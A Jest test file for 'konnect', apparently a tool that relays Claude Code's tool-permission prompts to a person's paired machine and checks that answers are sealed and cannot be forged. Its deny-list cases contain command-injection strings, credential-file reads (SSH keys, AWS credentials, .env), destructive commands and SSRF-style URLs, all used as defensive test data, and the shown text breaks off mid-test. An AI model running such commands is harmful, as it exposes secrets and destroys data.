// Answering an agent's question from elsewhere, against a service started here: konnect _ask (the
// hook Claude Code waits for), konnect agent questions and konnect agent answer. What the hook tells
// Claude Code for each answer, that it says nothing whenever it has no answer of the person's own,
// and that nothing of a tool's input reaches the service unsealed.
import { existsSync, mkdirSync, mkdtempSync, readdirSync, realpathSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterEach, expect, jest, test } from '@jest/globals';
import { ASK_HOOK_SECONDS, ASK_LOOK_LATER_MS, ASK_LOOK_MS, ASK_LOOK_SOON_MS, askingHost } from '../src/cmd-ask.js';
import { askingDir, harnessFile } from '../src/cmd-harness.js';
import { keepPairing } from '../src/host-ask.js';
import { NotYet, TeamClient, agentFile, fingerprint, keyOf, newCode, seal, teamFile, toolCommand } from '../src/konnect.js';
import { ASK_WAIT_MS, MAX_QUESTION_SEALED, alwaysRule, callOf, hookDecision, inputText, openQuestion, questionAnswerBound, questionBound, questionOf, readAnswer, sealAnswer, sealQuestion } from '../src/question.js';
import { hostFile } from '../src/teams.js';
import { browse, exitOf, fails, machine, pressing, teams } from './team.js';

afterEach(() => { process.exitCode = 0; jest.restoreAllMocks(); });

const REF = 'c'.repeat(32);
const T0 = Date.parse('2026-12-10T10:00:00Z');

test('a question and its answer are sealed as one question\'s, from one agent on one machine in one team: the bytes konnect\'s app writes too', () => {
  expect(questionBound('hub', 'desk', 'ann-helper', REF)).toBe(`konnect question v1\nhub\ndesk\nann-helper\n${REF}`);
  expect(questionAnswerBound('hub', 'desk', 'ann-helper', REF)).toBe(`konnect question answer v1\nhub\ndesk\nann-helper\n${REF}`);

  const key = keyOf(newCode(), 'hub', 'desk');
  const { body, rule } = questionOf(REF, 'Bash', { command: 'git status --short' }, '/home/ann/work', T0);
  expect(body).toEqual({ v: 1, ref: REF, tool: 'Bash', input: 'git status --short', cwd: '/home/ann/work', always: 'exactly this command again (git status --short), for the rest of this session', at: '2026-12-10T10:00:00.000Z' });
  expect(rule).toMatchObject({ toolName: 'Bash', ruleContent: 'git status --short' });
  const { sealed, body: carried } = sealQuestion(key, 'hub', 'desk', 'ann-helper', body);
  expect(carried).toEqual(body);
  expect(sealed).not.toContain('git');
  expect(openQuestion(key, 'hub', 'desk', 'ann-helper', REF, sealed)).toEqual(body);
  // Another team's, machine's, agent's or question's, or another code's: it doesn't open.
  for (const [team, host, agent, ref] of [['side', 'desk', 'ann-helper', REF], ['hub', 'mini', 'ann-helper', REF], ['hub', 'desk', 'ann-other', REF], ['hub', 'desk', 'ann-helper', 'd'.repeat(32)]]) {
    expect(() => openQuestion(key, team, host, agent, ref, sealed)).toThrow();
  }
  expect(() => openQuestion(keyOf(newCode(), 'hub', 'desk'), 'hub', 'desk', 'ann-helper', REF, sealed)).toThrow();

  // What is asked about is its first 2,000 characters, and the question says how many more there are: never cut without the count.
  const long = questionOf(REF, 'Bash', { command: `ls ${'é'.repeat(5000)}` }, undefined, T0);
  expect([...long.body.input]).toHaveLength(2000);
  expect(long.body.cut).toBe(3003);
  // No always for what isn't shown whole, though the command begins as one that only reads.
  expect(long.body.always).toBeUndefined();
  expect(long.rule).toBeUndefined();
  // A sealed question is one the service keeps: less is carried, and counted, until it is.
  const fit = sealQuestion(key, 'hub', 'desk', 'ann-helper', long.body);
  expect(fit.sealed.length).toBeLessThanOrEqual(MAX_QUESTION_SEALED);
  expect([...fit.body.input].length + fit.body.cut!).toBe(5003);
  expect(openQuestion(key, 'hub', 'desk', 'ann-helper', REF, fit.sealed)).toEqual(fit.body);
  expect(inputText('Grep', { pattern: 'x' })).toEqual({ text: '{\n "pattern": "x"\n}', cut: 0 });
  // Everything a tool is given is shown, never a chosen field alone: a command first, then each other key.
  expect(inputText('Bash', { command: 'ls', description: 'List files', run_in_background: true, dangerouslyDisableSandbox: true, timeout: 5 }).text).toBe('ls\ndescription: List files\nrun_in_background: true\ndangerouslyDisableSandbox: true\ntimeout: 5');
  // The folder is carried whole, however long; one too long to carry at all isn't asked.
  const deep = `/${'d'.repeat(700)}/work`;
  expect(sealQuestion(key, 'hub', 'desk', 'ann-helper', questionOf(REF, 'Bash', { command: 'ls' }, deep, T0).body).body.cwd).toBe(deep);
  expect(() => sealQuestion(key, 'hub', 'desk', 'ann-helper', questionOf(REF, 'Bash', { command: 'ls' }, `/${'d'.repeat(9000)}`, T0).body)).toThrow('too long to ask');
});

test('always adds a rule from a short list konnect keeps, and is offered for nothing else', () => {
  const home = mkdtempSync(join(realpathSync(tmpdir()), 'kn-rule-home-'));
  const work = join(home, 'work');
  const config = join(home, 'kc');
  mkdirSync(work); mkdirSync(config); mkdirSync(join(work, 'src'));
  writeFileSync(join(config, 'login.json'), '{}');
  symlinkSync(config, join(work, 'innocent'));
  symlinkSync(join(config, 'login.json'), join(work, 'notes.txt'));
  const at = { cwd: work, guarded: [config] };
  const bash = (command: string, more: Record<string, unknown> = {}) => alwaysRule('Bash', { command, ...more }, at)?.ruleContent;
  // What only reads: that exact command again, never commands that begin so.
  for (const c of ['git status', 'git status --short', 'ls', 'ls -la src', 'cat a.txt', 'head -n 5 a', 'tail -f log', 'wc -l a', 'grep -rn x src', 'pwd', 'which node', `cat ${work}/a.txt`]) expect(bash(c)).toBe(c);
  expect(alwaysRule('Bash', { command: 'cat a.txt' }, at)?.says).toBe('exactly this command again (cat a.txt), for the rest of this session');
  expect(bash('ls', { description: 'List files' })).toBe('ls');
  // Whatever else the call carries is not what the rule says: no rule.
  for (const more of [{ run_in_background: true }, { dangerouslyDisableSandbox: true }, { timeout: 600000 }, { anything: 'x' }]) expect(bash('ls', more)).toBeUndefined();
  expect(bash('ls', { run_in_background: false })).toBe('ls');
  // Everything else, the ways around a list of what to refuse among it. Nothing that runs the repository's own code.
  for (const c of [
    'npm test', 'npm run build', 'npm run test:unit', 'make', 'make check', 'pytest', 'pytest tests/unit', 'cargo test', 'cargo check', 'cargo build', 'go test ./...', 'go vet ./pkg/x', 'go build',
    'git -c alias.x=!id x', 'git -c core.pager=sh status', 'git log', 'git diff --output=/home/ann/.profile', 'git show', 'git branch -D main', 'git push', 'git',
    'nice sh', 'nice ls', 'python3.12 x.py', 'python3 -c "print(1)"', 'npm exec thing', 'npm run', 'npm install', 'npm --prefix /x test',
    'gh api /user', 'find . -exec rm {} +', 'find .', 'env X=1 ls', 'X=1 ls', 'xargs rm', 'sudo ls', 'bash -c ls', 'sh', 'rm -rf x', 'curl https://example.com', 'node x.js', 'npx thing', 'rg --pre sh x',
    'konnect agent list', 'konnect agent answer helper abcdef allow', 'konnect',
    'ls; rm x', 'ls && rm x', 'ls | sh', 'ls $(id)', 'ls `id`', 'ls > out', 'ls < in', 'ls\nrm x', 'ls \\\nx', 'ls $HOME', 'ls "a b"', "ls 'a'", 'ls  -la', ' ls', 'ls ', './ls', '/bin/ls', 'LS', 'ls\t-la', 'cat a # x', 'ls ~', 'ls :*', '',
    // konnect's own files, the person's keys, a .env file, by any name for them or a folder that holds them.
    `cat ${config}/login.json`, `ls ${config}`, `ls ${home}`, 'ls ..', 'cat ../kc/login.json', 'cat innocent/login.json', 'cat notes.txt', `grep -r code ${config}`, `grep --file=${config}/login.json x`,
    'cat .env', 'cat .env.local', 'cat src/.env', 'cat /home/ann/.ssh/id_ed25519', 'ls /home/ann/.ssh', 'cat /x/id_rsa', 'cat /home/ann/.config/konnect/hosts/hub/desk.json', 'grep -r x /', 'ls /', 'cat .aws/credentials', 'cat .netrc',
  ]) expect([c, bash(c)]).toEqual([c, undefined]);
  expect(alwaysRule('Bash', {})).toBeUndefined();
  // Without the folder it runs in, only a whole path can be told.
  expect(alwaysRule('Bash', { command: 'cat a.txt' })).toBeUndefined();
  expect(alwaysRule('Bash', { command: 'git status' })?.ruleContent).toBe('git status');

  // A file, by its whole path: that file alone, which is there, and is a file and not a folder or a link.
  const dir = mkdtempSync(join(realpathSync(tmpdir()), 'kn-rule-'));
  const file = join(dir, 'a.ts');
  writeFileSync(file, '');
  mkdirSync(join(dir, 'sub'));
  symlinkSync(file, join(dir, 'link.ts'));
  symlinkSync(join(dir, 'sub'), join(dir, 'sublink'));
  writeFileSync(join(dir, 'b!.ts'), '');
  writeFileSync(join(dir, ' c.ts'), '');
  expect(alwaysRule('Write', { file_path: file })).toMatchObject({ toolName: 'Edit', ruleContent: `/${file}` });
  expect(alwaysRule('Edit', { file_path: file })).toMatchObject({ toolName: 'Edit', ruleContent: `/${file}` });
  expect(alwaysRule('Read', { file_path: file })).toMatchObject({ toolName: 'Read', ruleContent: `/${file}` });
  // A file reached through a folder that is a link is not that path all the way down.
  writeFileSync(join(dir, 'sub', 'in.ts'), '');
  expect(alwaysRule('Edit', { file_path: join(dir, 'sub', 'in.ts') })).toBeDefined();
  expect(alwaysRule('Edit', { file_path: join(dir, 'sublink', 'in.ts') })).toBeUndefined();
  expect(alwaysRule('Read', { file_path: join(config, 'login.json') }, at)).toBeUndefined();
  for (const p of ['a.ts', dir, `${dir}/`, join(dir, 'sub'), `${dir}/sub/`, join(dir, 'new.ts'), join(dir, 'link.ts'), join(dir, 'sublink'), `${dir}/sub/../a.ts`, `${dir}//a.ts`, `${dir}/./a.ts`, `${dir}/*.ts`, `${dir}/**`,
    join(dir, 'b!.ts'), join(dir, ' c.ts'), `${file}/`, `${dir}\\a.ts`, `${dir}/a?.ts`, `${dir}/[a].ts`, '/']) expect([p, alwaysRule('Edit', { file_path: p })]).toEqual([p, undefined]);
  expect(alwaysRule('Read', { file_path: dir })).toBeUndefined();

  // A site, by its public name alone.
  expect(alwaysRule('WebFetch', { url: 'https://docs.example.com/a?b' })).toMatchObject({ ruleContent: 'domain:docs.example.com' });
  expect(alwaysRule('WebFetch', { url: 'https://docs.python.org/3/' })).toMatchObject({ toolName: 'WebFetch', ruleContent: 'domain:docs.python.org' });
  for (const u of ['file:///etc/passwd', 'http://localhost/x', 'http://127.0.0.1/x', 'http://[::1]/x', 'http://169.254.169.254/latest', 'http://2130706433/', 'http://intranet/x', 'http://printer.local/', 'http://db.internal/', 'http://a.localhost/', 'https://u:p@docs.python.org/', 'http://0x7f.1/', 'http://localtest.me/', 'http://app.lvh.me/', 'http://10.0.0.1.nip.io/', 'http://127-0-0-1.sslip.io/'])
    expect([u, alwaysRule('WebFetch', { url: u })]).toEqual([u, undefined]);
  // No rule names what any other tool runs with.
  expect(alwaysRule('mcp__files__delete', { path: '/x' })).toBeUndefined();
  expect(alwaysRule('Task', { prompt: 'x' })).toBeUndefined();
  expect(questionOf(REF, 'Bash', { command: 'python3 -c "1"' }, undefined, T0).body.always).toBeUndefined();
});

test('an answer is taken only when it opens as this question\'s: sealed with the machine\'s code, bound to the team, machine, agent and question, given after it, and one of three', () => {
  const code = newCode();
  const key = keyOf(code, 'hub', 'desk');
  const read = (sealed: unknown, now = T0 + 5_000) => readAnswer(key, 'hub', 'desk', 'ann-helper', REF, sealed, T0, now);
  const at = (ms: number) => new Date(ms).toISOString();
  const bound = questionAnswerBound('hub', 'desk', 'ann-helper', REF);
  for (const d of ['allow', 'deny', 'always'] as const) expect(read(sealAnswer(key, 'hub', 'desk', 'ann-helper', REF, d, T0 + 1_000))).toBe(d);

  // Forged without the code; sealed for another team, machine, agent or question; a question passed off as an answer.
  expect(read(sealAnswer(keyOf(newCode(), 'hub', 'desk'), 'hub', 'desk', 'ann-helper', REF, 'allow', T0 + 1_000))).toBeUndefined();
  expect(read(sealAnswer(keyOf(code, 'side', 'desk'), 'side', 'desk', 'ann-helper', REF, 'allow', T0 + 1_000))).toBeUndefined();
  expect(read(sealAnswer(key, 'hub', 'desk', 'ann-other', REF, 'allow', T0 + 1_000))).toBeUndefined();
  expect(read(sealAnswer(key, 'hub', 'desk', 'ann-helper', 'd'.repeat(32), 'allow', T0 + 1_000))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'allow', at: at(T0 + 1_000) }), questionBound('hub', 'desk', 'ann-helper', REF)))).toBeUndefined();
  // Bound to this question and saying another's word; a decision konnect doesn't know; something more than an answer.
  expect(read(seal(key, JSON.stringify({ v: 1, ref: 'd'.repeat(32), decision: 'allow', at: at(T0 + 1_000) }), bound))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'yes', at: at(T0 + 1_000) }), bound))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 2, ref: REF, decision: 'allow', at: at(T0 + 1_000) }), bound))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'allow', at: at(T0 + 1_000), updatedPermissions: [] }), bound))).toBeUndefined();
  // Given before the question was asked (an old answer, kept and sent again), or ahead of now.
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'allow', at: at(T0 - 10 * 60_000) }), bound))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'allow', at: at(T0 + 60 * 60_000) }), bound))).toBeUndefined();
  expect(read(seal(key, JSON.stringify({ v: 1, ref: REF, decision: 'allow', at: 'soon' }), bound))).toBeUndefined();
  for (const junk of [undefined, 7, '', 'not sealed', 'x'.repeat(9000)]) expect(read(junk)).toBeUndefined();

  // What Claude Code is told, exactly.
  expect(JSON.stringify(hookDecision('allow'))).toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}');
  expect(hookDecision('deny').hookSpecificOutput.decision).toEqual({ behavior: 'deny', message: expect.stringContaining('answered no') });
  expect(JSON.stringify(hookDecision('always', alwaysRule('Bash', { command: 'git status' })))).toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","updatedPermissions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status"}],"behavior":"allow","destination":"session"}]}}}');
  // Always with no rule to add allows this once.
  expect(hookDecision('always').hookSpecificOutput.decision).toEqual({ behavior: 'allow' });
});

test('Claude Code is given the hook that asks from elsewhere on a machine that hosts, beside the one it has, with time for ten minutes; not at all, and not where nothing hosts', () => {
  const entry = { command: '/usr/bin/node', args: ['/opt/konnect/konnect.mjs', 'mcp'], env: {} };
  const settings = (level?: 'ask' | 'all', ask?: { host: string; seconds: number; marks: string }) => {
    const run = toolCommand('claude', 'konnect-helper', entry, [], undefined, '/c/agents/hub/helper.harness.json', level, undefined, ask);
    return JSON.parse(run.args[run.args.indexOf('--settings') + 1]) as { hooks: Record<string, { hooks: { command: string; async?: boolean; timeout?: number }[] }[]> };
  };
  const ask = { host: 'desk', seconds: ASK_HOOK_SECONDS, marks: '/c/agents/hub/helper.asking' };
  expect(ASK_HOOK_SECONDS * 1000).toBeGreaterThan(ASK_WAIT_MS);
  const hosted = settings('ask', ask).hooks;
  expect(hosted.PermissionRequest[0].hooks).toEqual([
    { type: 'command', command: '/usr/bin/node /opt/konnect/konnect.mjs _harness', async: true },
    { type: 'command', command: '/usr/bin/node /opt/konnect/konnect.mjs _ask desk', timeout: 660 },
  ]);
  // A tool call's end runs konnect while a question is marked, and a new prompt takes the marks away.
  expect(hosted.PostToolUse[0].hooks[0].command).toBe('[ ! -e /c/agents/hub/helper.harness.json ] && [ ! -e /c/agents/hub/helper.asking ] || /usr/bin/node /opt/konnect/konnect.mjs _harness');
  expect(hosted.UserPromptSubmit[0].hooks[0].command).toBe('rm -rf /c/agents/hub/helper.harness.json /c/agents/hub/helper.asking');
  // At all nothing is asked; where nothing hosts, the hooks are as they were.
  expect(settings('all', ask).hooks.PermissionRequest[0].hooks).toHaveLength(1);
  const plain = settings('ask').hooks;
  expect(plain.PermissionRequest[0].hooks).toHaveLength(1);
  expect(plain.PostToolUse[0].hooks[0].command).toBe('[ ! -e /c/agents/hub/helper.harness.json ] || /usr/bin/node /opt/konnect/konnect.mjs _harness');
  expect(plain.UserPromptSubmit[0].hooks[0].command).toBe('rm -f /c/agents/hub/helper.harness.json');
});

test('konnect _ask carries a question to a paired machine and gives Claude Code the answer: allow, deny, always, nothing after ten minutes, nothing once answered at the terminal, nothing for an answer that isn\'t the person\'s', async () => {
  const { server, idp, signIn, ann: annId } = await teams();
  const desk = machine(server.url, 'ann-desk');
  const laptop = machine(server.url, 'ann-laptop');
  await signIn(desk, annId, 'hub');
  await signIn(laptop, annId, 'hub');
  await desk.run(['agent', 'add', 'helper'], { open: (u) => { idp.next(annId); void browse(u, pressing('decision=allow')); }, self: () => ({ command: 'node', args: ['k.mjs'] }) });
  const asHelper = { ...desk.env, KONNECT_TEAM: 'hub', KONNECT_AGENT: 'helper' };

  // A clock the test moves: each look of the hook's is two seconds on, and does what the test says happens meanwhile.
  let now = T0;
  let meanwhile: ((look: number) => Promise<void>) | undefined;
  const sent: { tool: string; args: Record<string, unknown> }[] = [];
  // Everything konnect asks of the service goes through the client's one call.
  const proto = TeamClient.prototype as unknown as { call: (tool: string, args?: Record<string, unknown>) => Promise<unknown> };
  const call = proto.call;
  jest.spyOn(proto, 'call').mockImplementation(async function (this: unknown, tool: string, args: Record<string, unknown> = {}) { sent.push({ tool, args }); return call.call(this, tool, args); });
  const hook = async (input: object, then?: (look: number) => Promise<void>, env: Record<string, string | undefined> = asHelper) => {
    let looks = 0;
    const began = now;
    meanwhile = then;
    // The hook never fails its harness, so what the test finds wrong meanwhile is kept and thrown after it; what it prints is its own alone.
    let wrong: unknown;
    const said: string[] = [];
    await desk.run(['_ask', 'desk'], { env, now: () => now, out: (l) => said.push(l), hookInput: async () => JSON.stringify(input), pause: async (ms) => { expect(ms).toBe(now - began < ASK_LOOK_SOON_MS ? ASK_LOOK_MS : ASK_LOOK_LATER_MS); now += ms; try { await meanwhile?.(++looks); } catch (e) { wrong ??= e; throw e; } } });
    if (wrong) throw wrong;
    return said.join('\n');
  };
  const asks = (command: string) => ({ hook_event_name: 'PermissionRequest', session_id: 'one', cwd: desk.cwd, permission_mode: 'default', tool_name: 'Bash', tool_input: { command }, permission_suggestions: [{ type: 'addRules', rules: [{ toolName: 'Bash' }], behavior: 'allow', destination: 'localSettings' }] });
  const waiting = async () => JSON.parse(await laptop.run(['agent', 'questions', '--json'], { now: () => now })) as Record<string, string>[];
  /** The laptop's answer to the one question that waits, by its ref as konnect agent questions shows it. */
  const say = async (decision: string, ...more: string[]) => laptop.run(['agent', 'answer', 'helper', (await waiting())[0].ref.slice(0, 8), decision, ...more], { now: () => now });
  const marks = () => { try { return readdirSync(askingDir('hub', 'helper', desk.env)); } catch { return []; } };

  // Plumbing, and an agent's: a person doesn't run it.
  // The hook says nothing and ends well whatever is wrong, since Claude Code reads one that fails as a refusal:
  // run by a person, as an agent whose name konnect can't read, with no machine, with an option it doesn't have.
  expect(await desk.run(['_ask', 'desk'], { hookInput: async () => '{}' })).toBe('');
  expect(await desk.run(['_ask', 'desk'], { env: { ...desk.env, KONNECT_TEAM: 'hub', KONNECT_AGENT: 'Not An Agent!' }, hookInput: async () => '{}' })).toBe('');
  expect(await desk.run(['_ask'], { env: { ...desk.env, KONNECT_TEAM: 'hub', KONNECT_AGENT: 'helper' }, hookInput: async () => '{}' })).toBe('');
  expect(await desk.run(['_ask', 'desk', '--frobnicate'], { env: { ...desk.env, KONNECT_TEAM: 'hub', KONNECT_AGENT: 'helper' }, hookInput: async () => '{}' })).toBe('');
  expect(desk.err).toEqual([]);
  // An empty --agent is no way to be the person, in an agent's environment or out of it.
  expect(await fails(desk.run(['agent', 'questions', '--agent', ''], { env: { ...desk.env, KONNECT_TEAM: 'hub', KONNECT_AGENT: 'helper' } }))).toBe('--agent needs an agent\'s name: leave it out to act as yourself');
  expect(await exitOf(desk.run(['agent', 'list', '--agent', '']))).toBe(2);
  // A machine that has never hosted has no pairing code: the hook says nothing at once, and nothing is asked.
  expect(askingHost('hub', desk.env)).toBeUndefined();
  expect(await hook(asks('git status'), async () => { throw new Error('it waited'); })).toBe('');
  expect(sent.filter((s) => s.tool.includes('question'))).toEqual([]);

  // The desk hosts: it has a code of its own, and the laptop is paired with it.
  const code = newCode();
  mkdirSync(dirname(hostFile('hub', 'desk', desk.env)), { recursive: true });
  writeFileSync(hostFile('hub', 'desk', desk.env), JSON.stringify({ instance: 'a'.repeat(32), code }));
  // As konnect host run tells the service: a question is asked from a machine its owner hosts in the team.
  const hosting = await TeamClient.open('hub', server.url, teamFile('hub', desk.env));
  try { await hosting.serveHost({ name: 'desk', instance: 'a'.repeat(32), public_key: fingerprint(keyOf(code, 'hub', 'desk'), 'hub', 'desk') }); } finally { await hosting.close(); }
  keepPairing('hub', 'desk', code, laptop.env);
  expect(askingHost('hub', desk.env)).toBe('desk');
  // konnect doctor says which it is, on each machine.
  const versions = async (cmd: string) => (cmd === 'claude' ? { code: 0, out: '2.1.327 (Claude Code)' } : { code: -1, out: '' });
  const latest = async () => undefined;
  expect(await desk.run(['doctor'], { exec: versions, latest }).catch(() => desk.out.join('\n'))).toContain('--  an agent run in claude here, in team hub, also asks you through konnect: answer from a machine or phone paired with desk (konnect agent answer)');
  expect(await laptop.run(['doctor'], { exec: versions, latest }).catch(() => laptop.out.join('\n'))).toContain('--  an agent run in claude here, in team hub, asks at its own terminal only: once this machine hosts');
  // A code the machine was only paired with is not its own.
  expect(askingHost('hub', laptop.env)).toBeUndefined();
  expect(await laptop.run(['agent', 'questions'])).toBe('None of your agents in team hub is asking anything.');
  expect(await fails(laptop.run(['agent', 'answer', 'helper', 'abcdef12', 'allow']))).toMatch(/^your agent helper has no question abcdef12 waiting/);
  expect(await fails(laptop.run(['agent', 'answer', 'helper', 'abcdef12', 'maybe']))).toMatch(/maybe isn't an answer$/);
  // The question is named: an answer is never for whichever happens to wait.
  expect(await exitOf(laptop.run(['agent', 'answer', 'helper', 'allow']))).toBe(2);
  expect(await fails(laptop.run(['agent', 'answer', 'helper', 'abc', 'allow']))).toMatch(/abc isn't a question's ref: give it as konnect agent questions shows it, its first 6 characters at least$/);

  // Allow, from the laptop. What waits is read there, unsealed, and anything a terminal would act on is shown as text.
  sent.length = 0;
  const secret = 'git status --porcelain=v2 hunter2-\u001b[31mred';
  let listed = '';
  expect(await hook(asks(secret), async (look) => {
    if (look !== 2) return;
    expect(marks()).toHaveLength(1);
    listed = await laptop.run(['agent', 'questions'], { now: () => now });
    expect(await waiting()).toMatchObject([{ agent: 'helper', machine: 'desk', tool: 'Bash', input: secret, cwd: desk.cwd }]);
    // A command that holds what a terminal would act on is never offered always.
    expect((await waiting())[0].always).toBeUndefined();
    // An agent doesn't answer, its own konnect or the service: the answer is the person's.
    const [{ ref }] = await waiting();
    expect(listed).toContain(`konnect agent answer helper ${ref.slice(0, 8)} allow | deny`);
    expect(await fails(desk.run(['agent', 'answer', 'helper', ref, 'allow'], { env: asHelper }))).toMatch(/agent/);
    // Nor does the machine it was asked on, as the person: its code is the machine's own, which whatever runs there reads.
    expect(await fails(desk.run(['agent', 'answer', 'helper', ref, 'allow'], { now: () => now }))).toBe('that question was asked on this machine (desk): answer it at the agent\'s own terminal here (konnect agent attach helper), or from another machine or a phone paired with this one');
    // KONNECT_AGENT set to nothing is no way to be the person either.
    expect(await fails(desk.run(['agent', 'answer', 'helper', ref, 'allow'], { env: { ...asHelper, KONNECT_AGENT: '' }, now: () => now }))).toBe('KONNECT_AGENT is set to nothing: unset it to act as yourself, or set it to an agent\'s name');
    expect(await desk.run(['agent', 'questions'], { now: () => now })).toMatch(/asked on this machine: answer at its terminal \(konnect agent attach helper\), or from a machine or phone paired with it/);
    // Another question's ref answers nothing.
    expect(await fails(laptop.run(['agent', 'answer', 'helper', ref.replace(/^./, (c) => (c === '0' ? '1' : '0')), 'allow'], { now: () => now }))).toMatch(/has no question/);
    expect(await fails(desk.run(['agent', 'questions'], { env: asHelper }))).toMatch(/agent/);
    expect(await say('allow')).toBe(`Answered allow: helper on desk, Bash\n      git status --porcelain=v2 hunter2-?[31mred\n    in ${desk.cwd}\nIf it was answered at its own terminal first, that answer stands.`);
    // Once: a second answer has nothing to answer.
    expect(await fails(laptop.run(['agent', 'answer', 'helper', ref, 'deny'], { now: () => now }))).toMatch(/has no question/);
  })).toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}');
  expect(listed).toContain('helper on desk, ');
  expect(listed).toContain('asks leave to use Bash');
  expect(listed).not.toContain('\u001b');
  expect(listed).toMatch(/konnect agent answer helper [0-9a-f]{8} allow \| deny$/);
  expect(marks()).toEqual([]);
  expect(await waiting()).toEqual([]);
  // Nothing of what was asked left the machine but sealed: the service was given the contract's plain fields and sealed text alone.
  const asked = sent.filter((s) => s.tool === 'konjir_ask_question');
  expect(asked).toHaveLength(1);
  expect(Object.keys(asked[0].args).sort()).toEqual(['host', 'ref', 'sealed']);
  expect(asked[0].args).toMatchObject({ host: 'desk', ref: expect.stringMatching(/^[0-9a-f]{32}$/), sealed: expect.stringMatching(/^[A-Za-z0-9_\-+/=.]+$/) });
  for (const s of sent.filter((x) => x.tool.includes('question') || x.tool.includes('answer'))) {
    expect(JSON.stringify(s.args)).not.toMatch(/hunter2|porcelain|git status|Bash/);
    expect(Object.keys(s.args).every((k) => ['host', 'ref', 'sealed', 'agent'].includes(k))).toBe(true);
  }

  // Deny, and always: the rule is konnect's own, never the harness's suggestion.
  expect(JSON.parse(await hook(asks('git push'), async (look) => { if (look === 1) await say('deny', '--on', 'desk'); }))).toEqual({ hookSpecificOutput: { hookEventName: 'PermissionRequest', decision: { behavior: 'deny', message: expect.stringContaining('answered no') } } });
  expect(await hook(asks('git status'), async (look) => { if (look === 1) expect(await say('always')).toMatch(/^Answered always: helper on desk, Bash\n {6}git status\n {4}in .*\n {4}always: exactly this command again \(git status\), for the rest of this session\n/); }))
    .toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","updatedPermissions":[{"type":"addRules","rules":[{"toolName":"Bash","ruleContent":"git status"}],"behavior":"allow","destination":"session"}]}}}');
  // Where always isn't offered it isn't given; allow is, for this once.
  expect(await hook(asks('python3 -c "print(1)"'), async (look) => {
    if (look !== 1) return;
    expect(await fails(say('always'))).toBe('always isn\'t offered for this question (Bash): answer allow, for this once, or deny');
    expect(await fails(say('allow', '--on', 'mini'))).toMatch(/has no question [0-9a-f]{8} waiting on mini/);
    await say('allow');
  })).toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}');

  // Ten minutes unanswered: the hook says nothing, so Claude Code's own question stands, and the question is taken back.
  let looked = 0;
  const from = now;
  expect(await hook(asks('git fetch'), async (look) => { looked = look; if (look === 1) expect(await waiting()).toHaveLength(1); })).toBe('');
  expect(now - from).toBe(ASK_WAIT_MS);
  // A look every two seconds for the first minute, and every five after.
  expect(looked).toBe(ASK_LOOK_SOON_MS / ASK_LOOK_MS + (ASK_WAIT_MS - ASK_LOOK_SOON_MS) / ASK_LOOK_LATER_MS);
  expect(await waiting()).toEqual([]);
  expect(marks()).toEqual([]);
  expect(existsSync(askingDir('hub', 'helper', desk.env))).toBe(false);

  // Answered at the terminal first: the tool call ends, the hook that says so takes the mark, and the question is taken back.
  const ended = (input: object) => desk.run(['_harness'], { env: asHelper, now: () => now, hookInput: async () => JSON.stringify(input) });
  expect(await hook(asks('git log'), async (look) => {
    if (look === 1) {
      // Another call's end leaves it, and so does the start of calls made in the same moment.
      await ended({ hook_event_name: 'PostToolUse', session_id: 'one', tool_name: 'Bash', tool_input: { command: 'ls' } });
      await ended({ hook_event_name: 'PreToolUse', session_id: 'one', tool_name: 'Read', tool_input: { file_path: '/x' } });
      expect(marks()).toEqual([expect.stringMatching(new RegExp(`^${callOf('Bash', { command: 'git log' })}\\.[0-9a-f]{32}$`))]);
      expect(await waiting()).toHaveLength(1);
      await ended({ hook_event_name: 'PostToolUse', session_id: 'one', tool_name: 'Bash', tool_input: { command: 'git log' } });
      expect(marks()).toEqual([]);
    }
    if (look > 1) throw new Error('it went on waiting');
  })).toBe('');
  expect(await waiting()).toEqual([]);
  // A late answer has nothing to answer.
  expect(await fails(laptop.run(['agent', 'answer', 'helper', 'abcdef12', 'allow'], { now: () => now }))).toMatch(/has no question/);

  // An answer that isn't this question's, put with the service by the person's own login without the code: as no answer.
  const asAnn = await TeamClient.open('hub', server.url, teamFile('hub', laptop.env));
  const asAgent = await TeamClient.open('hub', server.url, agentFile('hub', 'helper', desk.env), { kind: 'agent', label: 'helper' });
  try {
    const key = keyOf(code, 'hub', 'desk');
    let kept = '';
    const forged: ((q: { agent: string; ref: string }) => string)[] = [
      // Sealed without the machine's code.
      (q) => sealAnswer(keyOf(newCode(), 'hub', 'desk'), 'hub', 'desk', q.agent, q.ref, 'allow', now),
      // An answer the person gave another question, sent again.
      () => kept,
      // Sealed for this question and saying another's word.
      (q) => seal(key, JSON.stringify({ v: 1, ref: 'e'.repeat(32), decision: 'allow', at: new Date(now).toISOString() }), questionAnswerBound('hub', 'desk', q.agent, q.ref)),
      // Sealed for this question on another machine.
      (q) => sealAnswer(keyOf(code, 'hub', 'mini'), 'hub', 'mini', q.agent, q.ref, 'allow', now),
      // Given before the question was asked.
      (q) => sealAnswer(key, 'hub', 'desk', q.agent, q.ref, 'allow', now - 60 * 60_000),
    ];
    // An answer kept from an earlier question of the same agent's.
    expect(await hook(asks('git diff'), async (look) => {
      if (look !== 1) return;
      const [q] = await asAnn.questions();
      kept = sealAnswer(key, 'hub', 'desk', q.agent, q.ref, 'allow', now);
      // The service takes no answer from the agent's own session, sealed rightly or not.
      expect(await fails(asAgent.answerQuestion(q.agent, q.ref, kept))).toMatch(/agent/);
      expect(await fails(asAgent.questions())).toMatch(/agent/);
      await asAnn.answerQuestion(q.agent, q.ref, kept);
    })).toBe('{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow"}}}');
